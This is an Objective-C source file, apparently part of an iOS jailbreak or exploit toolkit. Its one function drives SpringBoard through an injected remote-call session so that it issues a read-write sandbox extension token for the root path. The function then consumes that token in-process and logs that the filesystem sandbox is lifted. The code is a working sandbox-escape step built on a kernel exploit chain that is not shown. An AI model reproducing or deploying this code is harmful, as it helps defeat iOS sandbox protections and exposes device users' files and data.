#import <Foundation/Foundation.h>
#import "../SettingsViewController.h"
#import "../TaskRop/RemoteCall.h"
#import "../kexploit/kernel_session.h"
#import "sandbox.h"

// File-access helpers shared by the current Settings actions.

int session_file_access_in_session(void) {
    uint64_t memRemote = remote_call_trojan_mem();
    if (!memRemote) {
        printf("[%s:%d] no active remote-call session\n", __FUNCTION__, __LINE__);
        return -1;
    }

    uint64_t pathRemote = memRemote;
    remote_writeStr(pathRemote, "/");

    const char* appSandboxReadExt = "com.apple.app-sandbox.read-write";
    uint64_t sandboxExtensionEntry = memRemote + 0x100;
    remote_writeStr(sandboxExtensionEntry, appSandboxReadExt);

    printf("[SBX] Asking SpringBoard to issue r/w token for \"/\" (com.apple.app-sandbox.read-write).\n");
    uint64_t tokenRemote = do_remote_call_stable(1000, "sandbox_extension_issue_file", sandboxExtensionEntry, pathRemote, 0, 0, 0, 0, 0, 0);
    if (!tokenRemote)
        return -1;

    char token[0x4000];
    memset(token, 0, 0x4000);
    if (!remote_read_string(tokenRemote, token, sizeof(token))) {
        do_remote_call_stable(100, "free", tokenRemote, 0, 0, 0, 0, 0, 0, 0);
        return -1;
    }
    do_remote_call_stable(100, "free", tokenRemote, 0, 0, 0, 0, 0, 0, 0);

    printf("[SBX] Token received — consuming in-process.\n");
    int64_t handle = sandbox_extension_consume(token);
    if (handle < 0)
        return -1;

    printf("[SBX] Extension consumed (handle=%lld) — filesystem sandbox lifted.\n", handle);
    return 0;
}
